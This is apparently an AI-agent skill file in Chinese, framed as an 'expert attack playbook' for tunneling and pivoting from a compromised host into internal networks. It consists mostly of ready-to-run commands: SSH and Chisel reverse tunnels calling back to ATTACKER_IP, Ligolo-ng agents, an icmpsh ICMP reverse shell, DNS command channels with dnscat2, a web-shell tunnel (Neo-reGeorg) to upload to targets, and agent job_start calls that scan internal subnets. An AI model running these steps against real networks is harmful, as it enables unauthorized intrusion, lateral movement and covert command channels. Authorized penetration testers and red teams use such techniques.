---
name: tunneling-and-pivoting
description: >-
  隧道与跳板——经失陷主机建立网络隧道含 SSH 隧道时用。
category: system
layer: technique
tags: [technique, system, tunneling, pivoting]
---

# 技能：隧道与跳板 —— 专家攻击剧本

> **加载判据**：专家级隧道与跳板技术。

## 1. SSH 隧道

### 本地端口转发

通过跳板机将本地端口转发到远程服务。

```bash
# 通过 localhost:3306 访问 INTERNAL_HOST:3306
ssh -L 3306:INTERNAL_HOST:3306 user@PIVOT -N

# 访问内部 Web 应用
ssh -L 8080:10.10.10.100:80 user@PIVOT -N
# 浏览：http://localhost:8080

# 绑定到所有接口（与队友共享）
ssh -L 0.0.0.0:8080:INTERNAL:80 user@PIVOT -N
```

### 远程端口转发

将本地服务暴露到跳板机所在网络。

```bash
# 让攻击者的 8000 端口在跳板机上以 pivot:9000 可访问
ssh -R 9000:127.0.0.1:8000 user@PIVOT -N

# 将攻击者的监听器暴露到内网
ssh -R 0.0.0.0:4444:127.0.0.1:4444 user@PIVOT -N
# 内网主机连接 PIVOT:4444 → 到达攻击者:4444
```

### 动态端口转发（SOCKS 代理）

```bash
# 在 localhost:1080 上创建 SOCKS4/5 代理
ssh -D 1080 user@PIVOT -N

# 与 proxychains 配合使用
echo "socks5 127.0.0.1 1080" >> /etc/proxychains4.conf
job_start(command="proxychains nmap -sT -Pn -p 80,443,445 INTERNAL_SUBNET/24", name="pivot-scan")   # RAPIER: 穿透扫描用后台作业

# 或与浏览器 SOCKS 代理配合 → 浏览内网 Web 应用
```

### 跳板主机（ProxyJump）

```bash
# 单跳
ssh -J jumphost user@TARGET

# 多跳
ssh -J jump1,jump2 user@TARGET

# 用于持久跳板的 SSH 配置
# ~/.ssh/config
Host internal-target
    HostName 10.10.10.100
    User admin
    ProxyJump user@jumphost.example.com
```## 2. Chisel

### 反向 SOCKS 代理（最常用）

```bash
# 攻击者：启动 chisel 服务端
chisel server --reverse --port 8080

# 受害者：以客户端身份回连，创建反向 SOCKS
chisel client ATTACKER_IP:8080 R:socks

# 结果：攻击者的 127.0.0.1:1080 上出现 SOCKS5 代理
job_start(command="proxychains nmap -sT -Pn INTERNAL/24", name="pivot-scan")   # RAPIER: 穿透扫描用后台作业
```

### 端口转发

```bash
# 转发特定端口
chisel client ATTACKER:8080 R:3306:INTERNAL_DB:3306

# 多个转发
chisel client ATTACKER:8080 R:3306:DB:3306 R:8080:WEB:80

# 反向端口转发（将攻击者服务暴露到受害者网络）
chisel client ATTACKER:8080 R:0.0.0.0:4444:127.0.0.1:4444
```## 3. Ligolo-ng

基于 TUN 接口的跳板 —— 无需 SOCKS 的透明路由。

```bash
# 攻击者：启动代理
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Agent（受害者）：连接到代理
ligolo-agent -connect ATTACKER_IP:11601 -ignore-cert

# 在 ligolo-proxy 控制台中：
>> session                    # 选择 agent 会话
>> ifconfig                   # 查看 agent 的网络接口
>> start                      # 启动隧道

# 在攻击者一端添加路由以访问内网
sudo ip route add 10.10.10.0/24 dev ligolo
sudo ip route add 172.16.0.0/16 dev ligolo
```

### 监听器（通过跳板接收反弹 shell）

```bash
# 在 ligolo-proxy 控制台中：
>> listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
# 内网主机连接 AGENT:4444 → 转发到攻击者:4444
```

### 双重跳板

```bash
# DMZ 上的 Agent 1 → 通往内网 1 的隧道
# 内网 1 上的 Agent 2 → 通往内网 2 的隧道
# 在攻击者一端为两个网络都添加路由
sudo ip route add 10.0.0.0/24 dev ligolo    # 经 agent 1
sudo ip route add 172.16.0.0/24 dev ligolo  # 经 agent 2
```## 4. SOCAT

```bash
# TCP 端口转发
socat TCP-LISTEN:8080,fork TCP:INTERNAL:80

# UDP 中继
socat UDP-LISTEN:53,fork UDP:INTERNAL_DNS:53

# 加密隧道
socat OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork TCP:INTERNAL:80

# 通过 socat 传输文件
# 接收端：
socat TCP-LISTEN:9999,fork file:received_file,create
# 发送端：
socat TCP:RECEIVER:9999 file:send_file
```## 5. ProxyChains / Proxifier

### ProxyChains 配置

```ini
# /etc/proxychains4.conf
strict_chain          # 任一代理失效则失败
# dynamic_chain       # 跳过失效代理
# random_chain        # 随机化代理顺序

[ProxyList]
socks5 127.0.0.1 1080        # 第一跳（SSH 动态转发）
socks5 127.0.0.1 1081        # 第二跳（如果串联）
```

```bash
# 用法
job_start(command="proxychains nmap -sT -Pn -p 22,80,445 10.10.10.0/24", name="pivot-scan")   # RAPIER: 穿透扫描用后台作业
proxychains crackmapexec smb 10.10.10.0/24
proxychains evil-winrm -i 10.10.10.50 -u admin -p pass
```## 6. Windows 跳板

### Netsh 端口转发

```cmd
:: 转发端口（需要管理员权限）
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=INTERNAL_IP

:: 列出转发
netsh interface portproxy show all

:: 删除
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

### Plink（PuTTY CLI）

```cmd
:: 动态 SOCKS（类似 ssh -D）
plink.exe -ssh -D 1080 -N user@ATTACKER

:: 远程端口转发
plink.exe -ssh -R 4444:127.0.0.1:4444 user@ATTACKER

:: 自动化（非交互式，接受主机密钥）
echo y | plink.exe -ssh -l user -pw password -R 9050:127.0.0.1:9050 ATTACKER
```## 7. DNS 隧道

```bash
# iodine —— IP-over-DNS
# 服务端（攻击者，配有指向攻击者的 NS 记录）：
iodined -f -c -P password 10.0.0.1 t1.yourdomain.com

# 客户端（受害者）：
iodine -f -P password t1.yourdomain.com
# 创建 dns0 接口 → 流量经其路由

# dnscat2 —— 基于 DNS 的命令通道
# 服务端：
ruby dnscat2.rb yourdomain.com
# 客户端：
./dnscat --dns=server=ATTACKER,port=53 --secret=SHARED_SECRET
```## 8. ICMP 隧道

```bash
# icmpsh —— ICMP 反弹 shell（Windows 上受害者无需 raw socket）
# 攻击者：
sysctl -w net.ipv4.icmp_echo_ignore_all=1
python3 icmpsh_m.py ATTACKER_IP VICTIM_IP

# 受害者（Windows）：
icmpsh.exe -t ATTACKER_IP

# ptunnel-ng —— TCP-over-ICMP
# 服务端：
ptunnel-ng -r INTERNAL_HOST -R 22
# 客户端：
ptunnel-ng -p PIVOT_IP -l 2222 -r INTERNAL_HOST -R 22
ssh -p 2222 user@127.0.0.1
```## 9. HTTP 隧道

```bash
# Neo-reGeorg —— 通过 Web shell 实现 SOCKS 代理
# 生成隧道 Web shell：
python3 neoreg.py generate -k PASSWORD

# 将 tunnel.php/aspx/jsp 上传到目标 Web 服务器

# 连接：
python3 neoreg.py -k PASSWORD -u http://TARGET/tunnel.php
# 127.0.0.1:1080 上的 SOCKS 代理

# Tunna —— HTTP 隧道（替代方案）
python2 proxy.py -u http://TARGET/conn.php -l 4444 -r 3389 -a INTERNAL_IP
```## 10. 跳板决策矩阵

| 允许的出网 | 工具 | 说明 |
|---|---|---|
| TCP 出站（任意端口） | Chisel、Ligolo-ng、SSH | 搭建最快 |
| 仅 TCP 80/443 | Chisel (HTTP/S)、Neo-reGeorg | 与 Web 流量混淆 |
| 仅 DNS（53/udp） | iodine、dnscat2 | 慢但隐蔽 |
| 仅 ICMP | ptunnel-ng、icmpsh | 受限极严的环境 |
| 无出网 | Bind shell + 入站端口转发 | 需要对跳板机的入站访问 |
| 仅有 Web shell | Neo-reGeorg、Tunna | 仅当 HTTP 文件上传可用时 |
## 11. 决策树

```
已控制主机 —— 需要访问内网
│
├── 能在跳板上安装工具？
│   ├── 是 + 允许出站 TCP？
│   │   ├── 需要透明路由？→ Ligolo-ng（§3）
│   │   ├── 需要 SOCKS 代理？→ Chisel 反向 SOCKS（§2）
│   │   └── 有 SSH？→ SSH 动态转发（§1）
│   │
│   ├── 是 + 仅允许 HTTP(S) 出站？
│   │   ├── 基于 HTTPS 的 Chisel（§2）
│   │   └── 上传 Web 隧道 → Neo-reGeorg（§9）
│   │
│   ├── 是 + 仅允许 DNS 出站？
│   │   └── iodine 或 dnscat2（§7）
│   │
│   └── 是 + 仅允许 ICMP？
│       └── ptunnel-ng 或 icmpsh（§8）
│
├── 无法安装工具（仅有 Web shell）？
│   └── 通过 Web shell 使用 Neo-reGeorg / Tunna（§9）
│
├── Windows 跳板？
│   ├── 有管理员权限？→ netsh portproxy（§6）
│   ├── 有 SSH 客户端？→ ssh.exe（Windows 10+）（§1）
│   └── 出站 SSH？→ plink（§6）
│
├── 需要多层跳板？
│   ├── Ligolo-ng：多个 agent + 路由叠加（§3）
│   ├── SSH ProxyJump 串联（§1）
│   └── 带多个 SOCKS 的 ProxyChains（§5）
│
└── 队友也需要访问？
    ├── 将 SOCKS 绑定在 0.0.0.0（ssh -L 0.0.0.0:...）
    └── 通过公共代理共享 Ligolo-ng 路由
```
